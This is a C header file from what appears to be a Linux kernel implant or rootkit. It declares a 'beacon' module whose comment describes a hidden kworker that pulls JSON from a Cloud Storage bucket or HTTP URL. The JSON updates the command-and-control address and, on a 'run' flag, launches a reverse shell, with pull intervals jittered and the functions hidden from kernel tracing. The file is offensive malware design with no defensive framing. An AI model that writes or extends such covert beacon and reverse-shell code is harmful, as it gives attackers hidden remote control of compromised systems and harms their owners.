#ifndef BEACON_H
#define BEACON_H

/* Dead-drop pull: every ~INTERVAL a hidden kworker fetches a URL (a public
 * object in a Cloud Storage bucket by default:
 *   https://storage.googleapis.com/<beacon_bucket>/<beacon_object>?t=<jiffies>
 * or any plain HTTP URL) and reads a small JSON:
 *   {"ip":"1.2.3.4","host":"x.tunnl.gg","port":4444,"run":true}
 * from it.  The result updates dyn_srv_* (so the C2 can move with no recompile)
 * and, if "run" is true, launches the reverse shell.  "run" is one-shot: it
 * must be re-set to true in the JSON to fire again.  Deleting the object,
 * an empty body, an invalid JSON ("run" missing/false) or a failed pull
 * re-arm the trigger and leave it waiting for the next valid run:true. */
#define BEACON_URL_MAX      256
#define BEACON_DEFAULT_MIN  30   /* minutes between pulls (30..180 window) */
#define BEACON_JITTER_MAX   150  /* random extra minutes */

notrace int  beacon_init(void);
notrace void beacon_exit(void);

#endif
